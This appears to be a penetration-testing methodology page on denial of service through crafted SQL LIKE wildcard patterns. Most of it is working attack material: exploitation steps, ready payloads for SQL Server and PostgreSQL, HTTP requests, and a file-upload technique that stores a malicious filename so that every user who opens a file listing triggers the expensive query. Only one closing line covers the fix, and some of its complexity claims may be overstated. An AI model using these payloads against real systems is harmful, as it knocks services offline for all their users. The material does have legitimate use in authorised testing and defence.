# SQL Wildcard Pattern DoS via Exponential Backtracking

## Overview

SQL wildcard DoS exploits `LIKE` operator with crafted patterns forcing database engine to perform exponential comparisons, exhausting CPU and causing service unavailability. Single authenticated request sufficient. Attack can be made persistent by storing malicious pattern via file upload — expensive query triggered by any subsequent user search.

## Indicators of Vulnerability

- Search fields, filters, or filename lookups accepting user input that appear to use SQL `LIKE` (bare `%` changes result set)
- File upload functionality where filenames stored in database and used in search/listing queries
- Response time increases noticeably when `%a%b%c%` submitted vs. plain string
- 503 or 504 gateway timeout following submission of wildcard-heavy pattern

## Exploitation Methodology

1. **Confirm LIKE operator usage.** Submit `%` alone in target field. If result set changes vs. empty query, backend uses `LIKE`. Confirm with `_` (single-char wildcard) to distinguish from full-text search.
2. **Baseline timing.** Normal search term → record response time. Low-complexity payload (`%a%b%`) → measure latency increase. Establishes proportional relationship.
3. **Identify database engine.** Check error messages, `X-Powered-By` headers. SQL Server = highest-risk target (native `[^x]` negative character class support).
4. **Select payload.** Use database-specific payload from variants below. Start with medium complexity, escalate until measurable delay or timeout.
5. **Test file upload vector.** Upload file whose filename is wildcard payload (e.g., `%n[^n]y[^j]l[^k]d[^l]h[^z]t[^k]b[^q]t[^q][^n]!%.txt`). Any page listing/searching uploaded files evaluates stored filename against `LIKE` on every execution.
6. **Document impact.** Single request producing >30-second delay or server-level timeout = sufficient DoS demonstration.

## Example Requests and Responses

### Direct search field injection

```http
GET /search?q=%25n%5B%5En%5Dy%5B%5Ej%5Dl%5B%5Ek%5Dd%5B%5El%5Dh%5B%5Ez%5Dt%5B%5Ek%5Db%5B%5Eq%5Dt%5B%5Eq%5D%5B%5En%5D!%25 HTTP/1.1
Host: target.example.com
Cookie: session=<valid_session_token>
```

URL-decoded:
```
%n[^n]y[^j]l[^k]d[^l]h[^z]t[^k]b[^q]t[^q][^n]!%
# % anchors scan for any position
# [^n] negative character class (SQL Server): next char must NOT be 'n'
# Alternating [^x]<char> pairs force engine to retry every offset after each mismatch
# Near-match string causes O(2^n) backtracking for string of length n
```

```http
HTTP/1.1 504 Gateway Timeout
```

### File upload with malicious filename

```http
POST /upload HTTP/1.1
Host: target.example.com
Content-Type: multipart/form-data; boundary=----Boundary
Cookie: session=<valid_session_token>

------Boundary
Content-Disposition: form-data; name="file"; filename="%n[^n]y[^j]l[^k]d[^l]h[^z]t[^k]b[^q]t[^q][^n]!%.txt"
Content-Type: text/plain

test
------Boundary--
```

Filename stored verbatim. Any subsequent query:

```sql
SELECT * FROM files WHERE filename LIKE '<stored_filename>'
-- Tests every possible alignment of each % anchor and [^x] pair against every row
```

## Validation and Impact Demonstration

### CONFIRM

```
Payload: %a%
Expected: returns all rows (% matches everything) — confirms unescaped LIKE injection

Payload: _
Expected: returns rows where field is exactly one character long — confirms _ is wildcard
```

### EXPLOIT

```
# Low complexity — baseline delay
Payload: %a%b%c%d%e%f%g%h%

# Maximum complexity — SQL Server negative character class
Payload: %n[^n]y[^j]l[^k]d[^l]h[^z]t[^k]b[^q]t[^q][^n]!%

# PostgreSQL SIMILAR TO variant
Payload: %(a|b|c|d|e|f|g|h|i|j|k|l|m|n|o|p|q|r|s|t|u|v|w|x|y|z){100}%

# ReDoS-style near-miss
Payload: %aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!%
# Trailing '!' never matches; engine exhausts all prefix alignments before returning
```

### POC

1. Send high-complexity payload to search endpoint. Record T1.
2. Send plain alphanumeric search term. Record T2.
3. T1/T2 ratio ≥ 10x at normal dataset sizes confirms exponential cost growth.
4. File upload vector: upload malicious filename → trigger file listing page. Expensive query now executes for every user visiting that page.

## Database-Specific Behavior

| Database | Wildcard Support | Backtracking Risk |
|------------|---------------------------------------------|----------------------------------------------------------------------|
| SQL Server | `%`, `_`, `[a-z]`, `[^a-z]` | **High** — `[^x]` pairs create worst-case exponential backtracking |
| MySQL | `%`, `_` only | Moderate — no character class support in LIKE |
| PostgreSQL | `%`, `_` for LIKE; full regex for SIMILAR TO | Moderate for LIKE; **High** for SIMILAR TO and regexp_match |
| SQLite | `%`, `_` only | Moderate |
| Oracle | `%`, `_` only | Moderate |

SQL Server is highest-risk. `[^x]` negative character class: each `[^x]<required_char>` pair adds one more dimension to backtracking search space → O(2^k) comparisons where k = number of such pairs.

## Key Takeaways

- Single authenticated HTTP request sufficient to exhaust database CPU; no flood required.
- File upload persistence vector converts transient self-DoS into stored DoS affecting all users who trigger search.
- SQL Server highest-risk backend; PostgreSQL `SIMILAR TO` equivalent risk.
- Severity scales with row count — most effective against large tables, but moderate tables produce measurable delays with maximum-complexity payload.
- Root fix: parameterised queries with wildcard character escaping on user input before `LIKE` interpolation; full-text search indexes eliminate vulnerability class entirely.
